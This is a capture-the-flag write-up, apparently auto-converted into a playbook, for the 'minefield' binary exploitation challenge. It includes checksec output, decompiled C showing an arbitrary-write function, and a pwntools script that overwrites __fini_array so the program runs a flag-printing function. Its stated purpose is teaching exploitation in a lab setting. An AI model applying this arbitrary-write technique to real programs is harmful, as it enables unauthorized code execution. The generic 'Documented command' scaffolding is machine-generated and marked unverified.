# minefield

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58A37A5CBB7DFDFB`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/minefield/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/minefield/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for minefield.

## Concept

The binary had Canary and NX enabled, guess no more stack overflows D: This binary eventually calls a function named mission which allow us to perform an arbitrary write. We also had a function named _ which peform cat flag for us.

## Objective

Reproduce the documented solution for minefield and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

pwntools, checksec

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ❯ checksec minefield
[*] '/media/d4mianwayne/New Volume/Projects/PwnLand/CTFs/CyberApocalypse2021/minefield/minefield'
    Arch:     amd64-64-little
    RELRO:    No RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
unsigned __int64 mission()
{
  _QWORD *v1; // [rsp+0h] [rbp-30h]
  char nptr[10]; // [rsp+14h] [rbp-1Ch] BYREF
  char v3[10]; // [rsp+1Eh] [rbp-12h] BYREF
  unsigned __int64 v4; // [rsp+28h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  printf("Insert type of mine: ");
  r(nptr);
  v1 = (_QWORD *)strtoull(nptr, 0LL, 0);
  printf("Insert location to plant: ");
  r(v3);
  puts("We need to get out of here as soon as possible. Run!");
  *v1 = strtoull(v3, 0LL, 0);
  return __readfsqword(0x28u) ^ v4;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
unsigned __int64 _()
{
  size_t v0; // rax
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  v0 = strlen(aMissionAccompl);
  write(1, aMissionAccompl, v0);
  system("cat flag*");
  return __readfsqword(0x28u) ^ v2;
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
from pwn import *

p = remote("{target_ip}", 32479)
elf = ELF("minefield")

# overwrite __fini_array
p.sendlineafter("> ", "2")
pause()
p.sendlineafter(": ", str(6295672))
p.sendlineafter(": ", str(elf.symbols['_']))

p.interactive()
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/minefield/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/minefield/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
